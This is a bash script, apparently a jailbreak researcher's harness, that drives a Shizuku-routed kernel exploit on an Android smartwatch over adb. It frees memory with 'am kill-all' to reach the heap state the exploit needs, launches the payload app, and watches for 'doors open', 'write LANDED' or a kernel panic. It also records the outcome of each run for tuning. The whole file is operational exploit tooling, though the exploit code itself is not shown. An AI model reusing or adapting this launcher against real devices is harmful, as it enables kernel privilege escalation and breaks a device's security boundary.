#!/usr/bin/env bash
# =============================================================================
# shizuku-trimrun.sh -- AFU + am kill-all + fire the Shizuku chain IMMEDIATELY.
#
# Why: measured 2026-10-06 12:2x -- AFU alone does NOT starve the buddy pool.
#   AFU, uptime 21 min : MemFree  21,880 kB  zone_free  5,470
#   after am kill-all  : MemFree 297,436 kB  zone_free 74,233
# (the two archived doors-open runs had MemFree 237/240 MB, zone_free 59k/60k.)
# So the "high memory" state the exploit wants is reachable in AFU on demand --
# no reboot, no post-boot window.  This fires inside that state.
#
# Requires AFU (BFU => ShizukuProvider is never instantiated => no binder =>
# NOT_RUNNING; measured 2026-10-06).  Refuses to fire in BFU.
#
# Safety: /data only.  A panic just reboots the watch; no partition is written.
# =============================================================================
set -u
ROOT="$(cd "$(dirname "$0")" && pwd)"
export MSYS_NO_PATHCONV=1
export ANDROID_SERIAL="${ANDROID_SERIAL:-C101X36101815}"
PKG_APP=io.github.ghostlock.dace
NATIVE_LOG=/data/local/tmp/.ghostlock_native.log
APP_LOG=/data/user_de/0/io.github.ghostlock.dace/files/jailbreak/payload.log
RUN_CAP="${RUN_CAP:-150}"
ROUTE_OVERRIDE="${ROUTE_OVERRIDE-}"
DRY=0
[ "${1:-}" = "--dry" ] && DRY=1

sh_() { timeout 60 adb shell "$1" 2>&1 | tr -d '\r'; }
online() { [ "$(timeout 5 adb get-state 2>/dev/null | tr -d '\r')" = "device" ]; }
boot_id() { sh_ 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | head -1; }
pstore_line() { sh_ "for f in /sys/fs/pstore/dmesg-ramoops-0 /sys/fs/pstore/console-ramoops-0; do grep -m1 '$1' \$f 2>/dev/null; done" | head -1; }
mem() { sh_ 'grep -E "^(MemFree|MemAvailable):" /proc/meminfo | tr "\n" " "; awk "/pages free/{s+=\$3} END{printf \"zone_free=%d\", s}" /proc/zoneinfo'; }

echo "=============== PRE ==============="
online || { echo "no device"; exit 3; }
ST="$(sh_ 'dumpsys user 2>/dev/null | grep -m1 "State:"' | tr -d '\r ')"
CE="$(sh_ 'getprop sys.user.0.ce_available')"
echo "[state] $ST  ce_available=$CE  uptime=$(sh_ 'cut -d. -f1 /proc/uptime')s"
case "$ST" in
  *RUNNING_UNLOCKED*) : ;;
  *) [ "$CE" = "true" ] && : || { echo "[refuse] BFU: ShizukuProvider is never instantiated, so the binder cannot arrive."; exit 4; } ;;
esac
sh_ 'ps -A -o PID,USER,NAME 2>/dev/null | grep shizuku_server' | sed 's/^/[shizuku] /'
[ -n "$(sh_ 'ps -A -o PID,NAME 2>/dev/null | grep -m1 shizuku_server')" ] || { echo "[refuse] shizuku_server not running; start it first"; exit 5; }
echo "[mem] before trim: $(mem)"

HOST_LC="${TMPDIR:-/tmp}/gl_logcat_trim.txt"
rm -f "$HOST_LC"
( timeout $((RUN_CAP + 60)) adb logcat -v time \
    -s GhostLock:V Shizuku:V ShizukuProvider:V GhostLockShizuku:V GhostLockSvc:V > "$HOST_LC" 2>&1 & )

echo "=============== TRIM + FIRE ==============="
sh_ 'am kill-all' >/dev/null 2>&1
echo "[mem] right after kill-all: $(mem)"
extra=""
[ "$DRY" = "1" ] && extra="$extra --ez dryrun true"
if [ -n "$ROUTE_OVERRIDE" ]; then extra="$extra --es runner_env GHOSTLOCK_ROUTE=$ROUTE_OVERRIDE"
else extra="$extra --es runner_env ''"; fi
PRE_MTIME="$(sh_ "stat -c %Y $NATIVE_LOG 2>/dev/null")"
bi0="$(boot_id)"
# force-stop FIRST: kill-all may leave our app cached, and a fresh process is what
# produces the foreground transition the server's ProcessObserver pushes on.
sh_ "am force-stop $PKG_APP" >/dev/null
sh_ "am start -n $PKG_APP/.RunActivity --ez autorun true --es route shizuku $extra" | head -2
echo "[mem] right after trigger: $(mem)"

t=0; res="timeout"; offline=0
while [ "$t" -lt "$RUN_CAP" ]; do
  sleep 5; t=$((t + 5))
  if sh_ "grep -qE 'did not arrive within|Shizuku is not ready' $APP_LOG 2>/dev/null && echo Y" | grep -q Y; then res="NO-BINDER"; break; fi
  if ! online; then offline=1; echo "  [t=${t}s] device offline (panic reboot in progress)"; continue; fi
  if [ "$offline" = "1" ]; then res="PANIC(reboot)  $(pstore_line 'Comm: ')  pc=$(pstore_line 'pc : ')"; break; fi
  bi="$(boot_id)"
  if [ -n "$bi" ] && [ "$bi" != "$bi0" ]; then res="PANIC(boot_id changed) $(pstore_line 'Comm: ')"; break; fi
  if sh_ "grep -q 'doors open' $NATIVE_LOG 2>/dev/null && echo Y" | grep -q Y; then res="DOORS OPEN"; break; fi
  if [ "$DRY" = "1" ] && sh_ "grep -q 'dry-run: target recognised' $NATIVE_LOG 2>/dev/null && echo Y" | grep -q Y; then res="DRY-OK"; break; fi
done
echo "[verdict] $res  (t=${t}s)"

echo
POST_MTIME="$(sh_ "stat -c %Y $NATIVE_LOG 2>/dev/null")"
if [ -z "$POST_MTIME" ]; then echo "!! no native log -> payload never spawned"
elif [ "${PRE_MTIME:-none}" = "$POST_MTIME" ]; then
  echo "!! NATIVE LOG NOT REWRITTEN (mtime $POST_MTIME) -> payload NEVER SPAWNED;"; \
  echo "!! everything below is STALE evidence from a previous run."
fi
sh_ "grep -m1 -E 'startup context' $NATIVE_LOG; grep -m1 -E 'build config' $NATIVE_LOG" 2>/dev/null | sed 's/^/  /'
STATE_LINE="$(sh_ "grep -m1 '^\[+\] state ' $NATIVE_LOG 2>/dev/null")"
echo "  $STATE_LINE"
echo "  $(sh_ "grep -o 'reclaim: pairs=[0-9]* used=[0-9]* queued_frag_pages=[0-9]*' $NATIVE_LOG 2>/dev/null | tail -1")"
sh_ "grep -n -E 'settle\] firing|offsets matched|prepare_kernel_page ok|route won|write LANDED|doors open|FAULT' $NATIVE_LOG 2>/dev/null | tail -12" | sed 's/^/  /'
echo "--- app side ---"
grep -aE "ShizukuProvider|binder received|Shizuku ready|UserService|rc=|error:" "$HOST_LC" 2>/dev/null | tail -10 | sed 's/^/  /'

BENCH="$ROOT/shizuku-bench.csv"
[ -f "$BENCH" ] || echo "ts,route,boot_ms,memfree_kB,memavail_kB,zone_free,pcp_sum,alloc_pages_per_s,reclaim_pairs,outcome" > "$BENCH"
gv() { echo "$STATE_LINE" | grep -o "$1=[0-9]*" | head -1 | cut -d= -f2; }
printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,"%s"\n' \
  "$(date '+%Y-%m-%dT%H:%M:%S')" "$(sh_ "grep -o 'route=[a-z]*' $NATIVE_LOG 2>/dev/null | head -1 | cut -d= -f2")" \
  "$(gv boot_ms)" "$(gv memfree)" "$(gv memavail)" "$(gv zone_free)" "$(gv pcp_sum)" "$(gv alloc_pages_per_s)" \
  "$(sh_ "grep -o 'reclaim: pairs=[0-9]*' $NATIVE_LOG 2>/dev/null | tail -1 | cut -d= -f2")" "$res" >> "$BENCH"
echo "[bench] -> $BENCH"; tail -2 "$BENCH" | sed 's/^/  /'

echo; echo "=============== POST ==============="
t=0; until online; do sleep 5; t=$((t + 5)); [ "$t" -gt 240 ] && break; done
sh_ 'echo "  enforce=$(getenforce) locked=$(getprop ro.boot.flash.locked) uptime=$(cut -d. -f1 /proc/uptime)s"; dumpsys bluetooth_manager 2>/dev/null | grep -E "crashed|state:" | sed "s/^/  BT /"'
